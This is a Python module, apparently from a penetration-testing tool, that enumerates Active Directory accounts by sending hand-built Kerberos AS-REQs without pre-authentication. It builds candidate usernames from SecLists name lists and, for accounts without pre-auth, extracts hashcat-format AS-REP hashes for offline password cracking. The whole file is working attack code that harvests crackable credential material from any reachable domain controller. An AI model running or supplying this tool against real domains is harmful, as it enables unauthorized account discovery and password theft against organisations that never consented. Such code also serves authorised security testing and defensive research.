"""Native Kerberos pre-auth probing (v0.7 "Breadth").

Unauthenticated AD account discovery that needs no session: send an AS-REQ with
no PA-ENC-TIMESTAMP for a candidate principal and read how the KDC answers.

  * KRB-ERROR 6  (C_PRINCIPAL_UNKNOWN)  -> the account does not exist
  * KRB-ERROR 25 (PREAUTH_REQUIRED)     -> the account exists (normal)
  * KRB-ERROR 18 (CLIENT_REVOKED)       -> exists but disabled / locked / expired
  * AS-REP (no error)                   -> exists AND requires no pre-auth, so its
                                           AS-REP is AS-REP-roastable (offline-crackable)

No password is ever sent, so this cannot lock accounts out (unlike a spray). It is
read-only enumeration - not evasion, not exploitation. The AS-REQ is built and the
reply classified with a tiny hand-rolled DER codec (no external Kerberos library),
mirroring the native MongoDB/Elasticsearch probes already in the project.
"""
from __future__ import annotations

import os
import socket
import struct
from pathlib import Path

_WORDLISTS = Path(__file__).resolve().parent / "wordlists"
_DEFAULT_USERLIST = _WORDLISTS / "ad-users.lst"

# SecLists username shortlists, used automatically when present to widen the
# bundled floor (first existing wins). Kept to *short* curated lists so the
# auto-enumeration stays bounded; a bigger list is an operator's own --userlist.
_SECLISTS_USERLISTS = (
    "/usr/share/seclists/Usernames/top-usernames-shortlist.txt",
    "/usr/share/seclists/Usernames/cirt-default-usernames.txt",
    "/usr/share/wordlists/seclists/Usernames/top-usernames-shortlist.txt",
)
# Cap for the auto-assembled default list, to bound Kerberos probe volume. An
# operator who passes an explicit list is trusted to size it themselves.
_MAX_DEFAULT_USERS = 1500


def seclists_userlist() -> str | None:
    """Path to a detected SecLists username shortlist, or None."""
    for p in _SECLISTS_USERLISTS:
        if Path(p).is_file():
            return p
    return None


# SecLists first/last-name corpora. Permuting these into first.last / flast is
# target-agnostic: it models the dominant real-world AD username convention
# (usernames derived from employee names), not any one environment.
_SECLISTS_NAME_DIRS = (
    "/usr/share/seclists/Usernames/Names",
    "/usr/share/wordlists/seclists/Usernames/Names",
)
_GIVEN_NAME_FILES = ("malenames-usa-top1000.txt", "femalenames-usa-top1000.txt")
_FAMILY_NAME_FILES = ("familynames-usa-top1000.txt",)


def _read_name_file(dirpath: str, fname: str) -> list[str]:
    try:
        return Path(dirpath, fname).read_text(encoding="utf-8", errors="ignore").split()
    except OSError:
        return []


def name_corpora() -> tuple[list[str], list[str]]:
    """(given_names, family_names) from a detected SecLists Names dir, in their
    frequency order; ([], []) if SecLists is not installed."""
    for d in _SECLISTS_NAME_DIRS:
        if Path(d).is_dir():
            given = [n for f in _GIVEN_NAME_FILES for n in _read_name_file(d, f)]
            family = [n for f in _FAMILY_NAME_FILES for n in _read_name_file(d, f)]
            if given and family:
                return given, family
    return [], []


def permute_usernames(given: list[str], family: list[str], limit: int) -> list[str]:
    """AD-style username candidates (first.last and flast) from name corpora,
    lower-cased, de-duplicated, capped at *limit*. Iterates the most common given
    names outermost so a bounded sweep spends its budget on the likeliest accounts.
    Seed with an operator's real OSINT names for a precise list; fall back to the
    SecLists corpora for a blind widening of the common-name floor."""
    out: list[str] = []
    seen: set[str] = set()
    for g in given:
        g = g.strip().lower()
        if not g:
            continue
        for fam in family:
            fam = fam.strip().lower()
            if not fam:
                continue
            for u in (f"{g}.{fam}", f"{g[0]}{fam}"):   # first.last, flast
                if u not in seen:
                    seen.add(u)
                    out.append(u)
                    if len(out) >= limit:
                        return out
    return out

# KDC error codes we act on (RFC 4120 §7.5.9).
_ERR_PRINCIPAL_UNKNOWN = 6
_ERR_CLIENT_REVOKED = 18
_ERR_PREAUTH_REQUIRED = 25


# ---- minimal DER encoding ------------------------------------------------

def _der_len(n: int) -> bytes:
    if n < 0x80:
        return bytes([n])
    b = bytearray()
    while n:
        b.insert(0, n & 0xFF)
        n >>= 8
    return bytes([0x80 | len(b)]) + bytes(b)


def _tlv(tag: int, body: bytes) -> bytes:
    return bytes([tag]) + _der_len(len(body)) + body


def _int(n: int) -> bytes:
    b = bytearray()
    x = n
    while True:
        b.insert(0, x & 0xFF)
        x >>= 8
        if (x == 0 and not (b[0] & 0x80)) or (x == -1 and (b[0] & 0x80)):
            break
    return _tlv(0x02, bytes(b))


def _gstr(s: str) -> bytes:
    return _tlv(0x1B, s.encode())


def _ctx(n: int, body: bytes) -> bytes:
    return _tlv(0xA0 | n, body)


def _seq(*items: bytes) -> bytes:
    return _tlv(0x30, b"".join(items))


def _principal(name_type: int, parts: list[str]) -> bytes:
    return _seq(_ctx(0, _int(name_type)),
                _ctx(1, _seq(*[_gstr(p) for p in parts])))


def build_as_req(user: str, realm: str) -> bytes:
    """A no-pre-auth AS-REQ for *user*@*realm* requesting a krbtgt ticket."""
    realm = realm.upper()
    nonce = int.from_bytes(os.urandom(4), "big") & 0x7FFFFFFF
    body = _seq(
        _ctx(0, _tlv(0x03, b"\x00" + struct.pack(">I", 0x40810010))),  # kdc-options
        _ctx(1, _principal(1, [user])),                     # cname (NT-PRINCIPAL)
        _ctx(2, _gstr(realm)),                              # realm
        _ctx(3, _principal(2, ["krbtgt", realm])),          # sname (NT-SRV-INST)
        _ctx(5, _tlv(0x18, b"20370913024805Z")),            # till
        _ctx(7, _int(nonce)),                               # nonce
        _ctx(8, _seq(_int(23), _int(17), _int(18))),        # etype: rc4, aes128, aes256
    )
    kdc_req = _seq(_ctx(1, _int(5)), _ctx(2, _int(10)), _ctx(4, body))
    return _tlv(0x6A, kdc_req)                              # [APPLICATION 10] AS-REQ


# ---- minimal DER decoding (just enough to read the KRB-ERROR code) -------

def _read_tlv(buf: bytes, i: int) -> tuple[int, bytes, int]:
    """(tag, content, next_index) for the TLV at buf[i]."""
    tag = buf[i]
    i += 1
    ln = buf[i]
    i += 1
    if ln & 0x80:
        k = ln & 0x7F
        ln = int.from_bytes(buf[i:i + k], "big")
        i += k
    return tag, buf[i:i + ln], i + ln


def _unwrap_app(buf: bytes) -> bytes:
    """Content of the inner SEQUENCE inside an [APPLICATION n] wrapper."""
    _, app_body, _ = _read_tlv(buf, 0)
    _, seq_body, _ = _read_tlv(app_body, 0)
    return seq_body


def _find_ctx(seq_body: bytes, want: int) -> bytes | None:
    i = 0
    while i < len(seq_body):
        tag, content, i = _read_tlv(seq_body, i)
        if tag == (0xA0 | want):
            return content
    return None


def classify(resp: bytes) -> tuple[str, int | None]:
    """(state, krb_error_code) from a KDC reply. state is one of
    valid / disabled / roastable / unknown / error."""
    if len(resp) < 2:
        return "error", None
    app = resp[0]
    if app == 0x6B:                                  # AS-REP: no pre-auth needed
        return "roastable", None
    if app == 0x7E:                                  # KRB-ERROR
        body = _unwrap_app(resp)
        ec = _find_ctx(body, 6)
        code = None
        if ec is not None:
            _, val, _ = _read_tlv(ec, 0)
            code = int.from_bytes(val, "big")
        if code == _ERR_PREAUTH_REQUIRED:
            return "valid", code
        if code == _ERR_CLIENT_REVOKED:
            return "disabled", code
        if code == _ERR_PRINCIPAL_UNKNOWN:
            return "unknown", code
        return "error", code
    return "error", None


def _send(host: str, req: bytes, timeout: float) -> bytes:
    """Kerberos over TCP: 4-byte big-endian length prefix each way."""
    with socket.create_connection((host, 88), timeout) as s:
        s.settimeout(timeout)
        s.sendall(struct.pack(">I", len(req)) + req)
        hdr = b""
        while len(hdr) < 4:
            chunk = s.recv(4 - len(hdr))
            if not chunk:
                return b""
            hdr += chunk
        n = struct.unpack(">I", hdr)[0]
        data = b""
        while len(data) < n:
            chunk = s.recv(n - len(data))
            if not chunk:
                break
            data += chunk
        return data


def probe_principal(host: str, user: str, realm: str,
                    timeout: float = 5) -> tuple[str, int | None]:
    try:
        resp = _send(host, build_as_req(user, realm), timeout)
    except OSError:
        return "error", None
    return classify(resp)


def extract_asrep_hash(resp: bytes, user: str, realm: str) -> str | None:
    """Build the hashcat $krb5asrep$ string from an AS-REP, for offline AS-REP
    roasting (mode 18200, etype 23). The enc-part cipher is checksum(16) || edata."""
    if not resp or resp[0] != 0x6B:
        return None
    try:
        encpart = _find_ctx(_unwrap_app(resp), 6)        # [6] enc-part
        if encpart is None:
            return None
        _, encseq, _ = _read_tlv(encpart, 0)             # EncryptedData SEQUENCE
        etype_ctx, cipher_ctx = _find_ctx(encseq, 0), _find_ctx(encseq, 2)
        if etype_ctx is None or cipher_ctx is None:
            return None
        _, etv, _ = _read_tlv(etype_ctx, 0)
        etype = int.from_bytes(etv, "big")
        _, cipher, _ = _read_tlv(cipher_ctx, 0)          # OCTET STRING content
    except (IndexError, ValueError):
        return None
    if etype == 23:                                      # RC4 - hashcat 18200
        return f"$krb5asrep$23${user}@{realm}:{cipher[:16].hex()}${cipher[16:].hex()}"
    if etype in (17, 18):                                # AES - tag etype for the operator
        return f"$krb5asrep${etype}${user}@{realm}:{cipher.hex()}"
    return None


def asrep_roast(host: str, user: str, realm: str, timeout: float = 5) -> str | None:
    """Request an AS-REP for a (roastable) principal and return its hashcat hash."""
    try:
        resp = _send(host, build_as_req(user, realm), timeout)
    except OSError:
        return None
    return extract_asrep_hash(resp, user, realm)


# A discovered account carries the state's flags for the identity model.
_STATE_FLAGS = {"roastable": ["asrep_roastable"], "disabled": ["disabled"]}


def load_userlist(path: str | os.PathLike | None = None,
                  name_sweep: int = 0) -> list[str]:
    """Candidate usernames. With an explicit *path*, use just that file. Otherwise
    assemble the bundled service-general floor (so universal built-ins are always
    probed first) plus a detected SecLists shortlist, de-duplicated and capped.
    When *name_sweep* > 0, append up to that many first.last / flast candidates
    permuted from the SecLists name corpora - a bounded blind widening for deep
    runs that catches common name-derived accounts on any domain."""
    files: list[str | os.PathLike] = [path] if path else [_DEFAULT_USERLIST]
    if path is None and (sl := seclists_userlist()):
        files.append(sl)
    out: list[str] = []
    seen: set[str] = set()
    for f in files:
        try:
            lines = Path(f).read_text(encoding="utf-8", errors="ignore").splitlines()
        except OSError:
            continue
        for ln in lines:
            u = ln.strip()
            if u and not u.startswith("#") and u.lower() not in seen:
                seen.add(u.lower())
                out.append(u)
    if path:
        return out
    out = out[:_MAX_DEFAULT_USERS]
    if name_sweep > 0:
        given, family = name_corpora()
        for u in permute_usernames(given, family, name_sweep):
            if u not in seen:               # permutations are already lower-cased
                seen.add(u)
                out.append(u)
    return out


def enumerate_users(host: str, realm: str, usernames: list[str],
                    timeout: float = 5) -> list[dict]:
    """Probe each candidate; return identity-account dicts for the ones that
    exist (valid / disabled / AS-REP-roastable). Unknown principals are dropped."""
    domain = realm.lower()
    found: list[dict] = []
    for u in usernames:
        state, _ = probe_principal(host, u, realm, timeout)
        if state in ("valid", "disabled", "roastable"):
            acc = {"username": u, "domain": domain, "rid": None,
                   "flags": list(_STATE_FLAGS.get(state, []))}
            if state == "roastable":
                h = asrep_roast(host, u, realm, timeout)
                if h:
                    acc["asrep_hash"] = h           # for the hashcat loot file
            found.append(acc)
    return found
